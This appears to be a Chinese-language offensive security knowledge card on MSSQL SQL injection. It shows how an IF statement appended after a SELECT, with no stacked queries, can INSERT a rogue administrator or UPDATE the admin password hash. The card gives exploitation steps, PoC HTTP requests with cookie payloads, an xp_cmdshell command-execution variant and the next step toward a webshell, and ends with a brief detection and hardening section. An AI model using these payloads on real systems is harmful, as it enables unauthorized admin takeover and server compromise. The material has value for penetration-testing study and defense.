---
id: web-generic-sqli-mssql-if-conditional-insert-update-admin
title: MSSQL 注入无堆叠也能写管理员：用 IF 语句把 INSERT/UPDATE 续在原 SELECT 后面
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-if-conditional-dml-without-stacking
aliases:
- if(1=1) insert
- MSSQL IF 注入加管理员
- 注入改管理员密码
- 无堆叠 DML
- IF 1=1 update
- SQL Server 注入写账号
tags:
- sqli
- mssql
- if-statement
- insert
- update
- admin-takeover
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T02:06:47+08:00'
  notes: 已对照原文与图34-39核对：admin 后台/本地 SQL Server 验证 select * from admin where id=-1 if 1=1 insert into admin values(6,'666','666') 返回查询已成功执行（图36），原文目标 payload user_id=42681 if(1=1) insert into[SysAdmin](SysAdmin1,SysAdmin2,SysAdmin3,SysAdmin5) ... 与 if(1=1) update[SysAdmin]set SysAdmin2=... where SysAdmin0=1 均一致；已把『IF 成败不影响原 SELECT』修正为条件假不影响、DML 出错整个批处理报错。未复跑目标；原文插入语句本身无截图（作者注明），仅本地等价验证图。
---

## 一句话结论

在 SQL Server 中，`IF` 是语句级关键字，可以紧跟在一个完整 SELECT 之后开始新语句，不需要分号；因此当注入点不支持堆叠查询（`;` 被过滤或驱动不允许多语句）时，仍可用 `user_id=42681 if(1=1) insert into [SysAdmin](...) values(...)--++` 把 INSERT 续在原查询后面，或 `if(1=1) update[SysAdmin]set SysAdmin2='<已知哈希>' where SysAdmin0=1` 直接改管理员密码，从而进入后台。

## 原理

- T-SQL 的批处理允许语句之间不写分号；`IF` 作为保留关键字可以开启一条新语句。原注入点的 SQL 形如 `select ... from card where card10=<用户输入> and card5=1`，把输入写成 `42681 if(1=1) insert into [SysAdmin](...) values(...)--++` 后，解析器在 `42681` 结束表达式，`if` 开始新语句，`--` 注释掉原查询剩余部分。
- 这与堆叠注入的区别：不依赖 `;` 与驱动/接口的多语句开关，只要数据库是 SQL Server 且关键字未被过滤，就能在同一请求里执行 DML；很多只防 `;` 或只允许单条 SELECT 的防护会漏掉它。
- `IF` 后可接 `INSERT`/`UPDATE`/`DELETE`/`EXEC`/`WAITFOR` 等任意语句：权限允许时可直接 `exec master..xp_cmdshell`，无 xp_cmdshell 时则写管理员/改密，再利用后台功能（如执行 SQL、备份）继续。
- 写管理员要求知道管理员表/列名（本例源码审计得到 `SysAdmin`、`SysAdmin0/1/2/3/5`）并能生成目标系统认识的密码哈希；插入账号权限不足时，直接 UPDATE 已有 admin 行的哈希列更稳。
- 原查询只要语法能收尾（数字型注入最方便）即可续接 `IF`：条件为假时只执行原 SELECT、响应不变；条件为真而 DML 因权限/表结构报错时，整个批处理会返回数据库错误，可据错误内容判断权限与列名。

## 触发条件

- 后端为 Microsoft SQL Server，注入点为数字型或可闭合的字符串型。
- 数据库账号对目标表有 INSERT/UPDATE 权限（db_owner 或表级授权）。
- `;` 堆叠被拦截或不可用，但 `IF`、`INSERT`、`UPDATE` 关键字未被过滤。
- 已知管理员表名、列名与密码哈希算法（源码审计/报错/默认值）。

## 利用步骤

1. 确认注入与权限：用 `if(1=1) waitfor delay '0:0:3'--` 观察延时，判断 IF 与语句续接可用。
2. 读管理员表结构：从源码或 `information_schema.columns`/`sys.columns` 取表名与列名。
3. 插入测试管理员：`if(1=1) insert into[SysAdmin](SysAdmin1,SysAdmin2,...) values('test','<哈希>',...)--++`。
4. 若新账号权限不足，改为更新已有 admin：`if(1=1) update[SysAdmin]set SysAdmin2='<已知明文对应哈希>' where SysAdmin0=1--++`。
5. 用已知明文登录后台，利用后台的 SQL 执行、备份、模板等功能继续 getshell。

## PoC

```http
GET /xxx_info.aspx?card_id=80990703 HTTP/1.1
Host: target
Cookie: user_id=42681 if(1=1) insert into[SysAdmin](SysAdmin1,SysAdmin2,SysAdmin3,SysAdmin5) values('test','A6AFBBCBF8BE7668','test','2099/11/18 12:36:00')--++;
```

```http
GET /xxx_info.aspx?card_id=80990703 HTTP/1.1
Host: target
Cookie: user_id=42681 if(1=1) update[SysAdmin]set SysAdmin2='a6afbbcbf8be7668' where SysAdmin0=1--++;
```

```sql
-- SQL Server 本地等价验证
select * from admin where id=-1 if 1=1 insert into admin values(6,'666','666')
-- 返回「查询已成功执行」
```

## 变体与关联

- 变体：`if(1=1) exec master..xp_cmdshell 'whoami'--` 在 xp_cmdshell 开启且权限足够时直接命令执行；关闭时退回写账号。
- 变体：用 `if not exists(select 1 from SysAdmin where SysAdmin1='test') insert ...` 避免重复插入报错。
- 变体：字符串型注入点先闭合引号再续 `;` 或空格+`if`；MSSQL 也允许 `WAITFOR` 做时间盲注验证。
- 关联：[[web-generic-sqli-stacked-query-statement-chaining]] 是 MySQL 分号堆叠路径；本卡是不依赖分号的 MSSQL IF 语句续接。[[web-generic-sqli-mssql-backup-sp-makewebtask-webshell]] 是进入后台/具备 db_owner 后的下一步 getshell。
- 边界：数据库账号只读、WAF 拦截 `insert`/`update`/`if`、管理员表哈希算法未知或带盐不可伪造时失效。

## 检测与防御

- 检测：请求参数出现 `if(1=1)`、`if 1=1`、`insert into`、`update[...]set` 等数据库关键字；同一 IP 在注入请求后出现后台登录；SQL 日志出现 SELECT 后紧跟 IF/DML 的批处理。
- 修复：参数化查询/类型强转，杜绝拼接；数据库账号按最小权限，禁止 Web 账号对账号表写。
- 加固：WAF 使用词法/语法解析拦截 IF 后接 DML；关闭详细错误回显；管理员密码使用带盐慢哈希，降低哈希伪造价值。
